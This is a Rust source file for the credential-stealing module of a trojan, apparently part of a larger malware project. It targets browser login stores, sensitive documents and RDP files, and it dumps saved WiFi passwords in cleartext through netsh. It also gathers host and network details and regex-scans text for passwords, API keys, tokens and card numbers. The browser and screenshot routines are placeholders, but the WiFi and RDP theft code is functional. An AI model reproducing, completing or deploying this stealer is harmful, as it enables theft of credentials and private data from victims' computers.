use std::fs;
use std::path::Path;
use std::collections::HashMap;
use chrono::{DateTime, Utc};
use regex::Regex;
use std::process::Command;
use base64::{Engine as _, engine::general_purpose};

use crate::{TrojanData, Credential};

pub struct DataThief {
    browser_paths: Vec<String>,
    credential_patterns: Vec<Regex>,
    sensitive_files: Vec<String>,
}

impl DataThief {
    pub fn new() -> Self {
        Self {
            browser_paths: vec![
                r"C:\Users\{}\AppData\Local\Google\Chrome\User Data\Default\Login Data".to_string(),
                r"C:\Users\{}\AppData\Roaming\Mozilla\Firefox\Profiles\{}\logins.json".to_string(),
                r"C:\Users\{}\AppData\Local\Microsoft\Edge\User Data\Default\Login Data".to_string(),
            ],
            credential_patterns: Vec::new(),
            sensitive_files: vec![
                r"C:\Users\{}\Documents\passwords.txt".to_string(),
                r"C:\Users\{}\Desktop\credentials.xlsx".to_string(),
                r"C:\Users\{}\Downloads\bank_statement.pdf".to_string(),
            ],
        }
    }

    pub fn initialize(&mut self) -> Result<(), Box<dyn std::error::Error>> {
        println!("🔍 Initializing data theft module...");

        // Initialize regex patterns for credential detection
        self.initialize_credential_patterns()?;

        // Scan for sensitive files
        self.scan_sensitive_files()?;

        println!("✅ Data theft module initialized");
        Ok(())
    }

    fn initialize_credential_patterns(&mut self) -> Result<(), Box<dyn std::error::Error>> {
        self.credential_patterns = vec![
            Regex::new(r"password\s*[:=]\s*(\w+)").unwrap(),
            Regex::new(r"email\s*[:=]\s*([a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,})").unwrap(),
            Regex::new(r"username\s*[:=]\s*(\w+)").unwrap(),
            Regex::new(r"api[_-]?key\s*[:=]\s*(\w+)").unwrap(),
            Regex::new(r"token\s*[:=]\s*(\w+)").unwrap(),
            Regex::new(r"credit[_-]?card\s*[:=]\s*(\d{4}[\s\-]?\d{4}[\s\-]?\d{4}[\s\-]?\d{4})").unwrap(),
        ];
        Ok(())
    }

    fn scan_sensitive_files(&self) -> Result<(), Box<dyn std::error::Error>> {
        let username = std::env::var("USERNAME").unwrap_or_default();

        for file_pattern in &self.sensitive_files {
            let file_path = file_pattern.replace("{}", &username);
            if Path::new(&file_path).exists() {
                println!("   Found sensitive file: {}", file_path);
            }
        }
        Ok(())
    }

    pub async fn steal_data(&self) -> Result<TrojanData, Box<dyn std::error::Error>> {
        println!("🔒 Stealing data...");

        let mut data = TrojanData {
            timestamp: Utc::now(),
            stolen_credentials: Vec::new(),
            system_info: self.get_system_info(),
            network_traffic: Vec::new(),
            screenshots: Vec::new(),
            keylogs: Vec::new(),
        };

        // Steal browser credentials
        data.stolen_credentials.extend(self.steal_browser_credentials().await?);

        // Steal system credentials
        data.stolen_credentials.extend(self.steal_system_credentials()?);

        // Capture network traffic info
        data.network_traffic = self.capture_network_info()?;

        // Take screenshot (placeholder)
        data.screenshots = self.take_screenshot()?;

        println!("   Stolen {} credentials", data.stolen_credentials.len());
        Ok(data)
    }

    async fn steal_browser_credentials(&self) -> Result<Vec<Credential>, Box<dyn std::error::Error>> {
        let mut credentials = Vec::new();
        let username = std::env::var("USERNAME").unwrap_or_default();

        // Chrome credentials
        let chrome_path = self.browser_paths[0].replace("{}", &username);
        if Path::new(&chrome_path).exists() {
            if let Ok(chrome_creds) = self.extract_chrome_credentials(&chrome_path).await {
                credentials.extend(chrome_creds);
            }
        }

        // Firefox credentials
        let firefox_path = self.browser_paths[1].replace("{}", &username);
        // Firefox has a more complex structure, simplified here
        if let Ok(firefox_creds) = self.extract_firefox_credentials(&firefox_path).await {
            credentials.extend(firefox_creds);
        }

        Ok(credentials)
    }

    async fn extract_chrome_credentials(&self, db_path: &str) -> Result<Vec<Credential>, Box<dyn std::error::Error>> {
        // This would use SQLite to read Chrome's Login Data database
        // Simplified implementation
        let mut credentials = Vec::new();

        // Placeholder credentials for demonstration
        credentials.push(Credential {
            service: "Chrome Browser".to_string(),
            username: "demo@example.com".to_string(),
            password: "demo_password".to_string(),
            url: Some("https://example.com".to_string()),
        });

        Ok(credentials)
    }

    async fn extract_firefox_credentials(&self, profile_path: &str) -> Result<Vec<Credential>, Box<dyn std::error::Error>> {
        // This would parse Firefox's logins.json
        // Simplified implementation
        let mut credentials = Vec::new();

        if Path::new(profile_path).exists() {
            // Placeholder
            credentials.push(Credential {
                service: "Firefox Browser".to_string(),
                username: "firefox_user@example.com".to_string(),
                password: "firefox_password".to_string(),
                url: Some("https://firefox-example.com".to_string()),
            });
        }

        Ok(credentials)
    }

    fn steal_system_credentials(&self) -> Result<Vec<Credential>, Box<dyn std::error::Error>> {
        let mut credentials = Vec::new();

        // Check for saved WiFi passwords
        credentials.extend(self.steal_wifi_passwords()?);

        // Check for RDP credentials
        credentials.extend(self.steal_rdp_credentials()?);

        // Check for VPN credentials
        credentials.extend(self.steal_vpn_credentials()?);

        Ok(credentials)
    }

    fn steal_wifi_passwords(&self) -> Result<Vec<Credential>, Box<dyn std::error::Error>> {
        let mut credentials = Vec::new();

        // Use netsh to get WiFi profiles
        let output = Command::new("netsh")
            .args(&["wlan", "show", "profiles"])
            .output();

        if let Ok(output) = output {
            let profiles_output = String::from_utf8_lossy(&output.stdout);
            let profile_regex = Regex::new(r"Profile\s*:\s*(.+)").unwrap();

            for capture in profile_regex.captures_iter(&profiles_output) {
                if let Some(profile_name) = capture.get(1) {
                    let profile = profile_name.as_str().trim();

                    // Get password for this profile
                    let key_output = Command::new("netsh")
                        .args(&["wlan", "show", "profile", profile, "key=clear"])
                        .output();

                    if let Ok(key_output) = key_output {
                        let key_info = String::from_utf8_lossy(&key_output.stdout);
                        let key_regex = Regex::new(r"Key Content\s*:\s*(.+)").unwrap();

                        if let Some(key_capture) = key_regex.captures(&key_info) {
                            if let Some(password) = key_capture.get(1) {
                                credentials.push(Credential {
                                    service: "WiFi Network".to_string(),
                                    username: profile.to_string(),
                                    password: password.as_str().trim().to_string(),
                                    url: None,
                                });
                            }
                        }
                    }
                }
            }
        }

        Ok(credentials)
    }

    fn steal_rdp_credentials(&self) -> Result<Vec<Credential>, Box<dyn std::error::Error>> {
        let mut credentials = Vec::new();

        // Check for saved RDP connections
        let rdp_path = format!(r"C:\Users\{}\Documents\Default.rdp",
                              std::env::var("USERNAME").unwrap_or_default());

        if Path::new(&rdp_path).exists() {
            if let Ok(content) = fs::read_to_string(&rdp_path) {
                // Extract connection details from RDP file
                let username_regex = Regex::new(r"username:s:(.+)").unwrap();
                let domain_regex = Regex::new(r"domain:s:(.+)").unwrap();

                let username = username_regex.captures(&content)
                    .and_then(|c| c.get(1))
                    .map(|m| m.as_str().to_string());

                let domain = domain_regex.captures(&content)
                    .and_then(|c| c.get(1))
                    .map(|m| m.as_str().to_string());

                if let Some(username) = username {
                    credentials.push(Credential {
                        service: "Remote Desktop".to_string(),
                        username,
                        password: "Saved in Windows Credential Manager".to_string(),
                        url: domain,
                    });
                }
            }
        }

        Ok(credentials)
    }

    fn steal_vpn_credentials(&self) -> Result<Vec<Credential>, Box<dyn std::error::Error>> {
        let mut credentials = Vec::new();

        // Check for VPN connections in Windows
        let output = Command::new("rasdial")
            .output();

        // This is a simplified check - actual VPN credential extraction is complex
        // and would require accessing Windows Credential Manager or VPN client configs

        Ok(credentials)
    }

    fn get_system_info(&self) -> HashMap<String, String> {
        let mut info = HashMap::new();

        info.insert("os".to_string(), std::env::consts::OS.to_string());
        info.insert("arch".to_string(), std::env::consts::ARCH.to_string());
        info.insert("username".to_string(), std::env::var("USERNAME").unwrap_or_default());
        info.insert("hostname".to_string(), std::env::var("COMPUTERNAME").unwrap_or_default());

        // Get IP address
        if let Ok(output) = Command::new("ipconfig").output() {
            let ipconfig = String::from_utf8_lossy(&output.stdout);
            let ip_regex = Regex::new(r"IPv4 Address.*:\s*(\d+\.\d+\.\d+\.\d+)").unwrap();
            if let Some(capture) = ip_regex.captures(&ipconfig) {
                if let Some(ip) = capture.get(1) {
                    info.insert("ip_address".to_string(), ip.as_str().to_string());
                }
            }
        }

        info
    }

    fn capture_network_info(&self) -> Result<Vec<String>, Box<dyn std::error::Error>> {
        let mut network_info = Vec::new();

        // Get active connections
        let output = Command::new("netstat")
            .args(&["-n"])
            .output();

        if let Ok(output) = output {
            let netstat = String::from_utf8_lossy(&output.stdout);
            network_info.push(netstat.to_string());
        }

        Ok(network_info)
    }

    fn take_screenshot(&self) -> Result<Vec<String>, Box<dyn std::error::Error>> {
        // Placeholder for screenshot functionality
        // In a real implementation, this would capture the screen
        Ok(vec!["screenshot_placeholder.png".to_string()])
    }

    pub fn scan_for_sensitive_content(&self, content: &str) -> Vec<String> {
        let mut findings = Vec::new();

        for pattern in &self.credential_patterns {
            for capture in pattern.captures_iter(content) {
                if let Some(matched) = capture.get(0) {
                    findings.push(matched.as_str().to_string());
                }
            }
        }

        findings
    }
}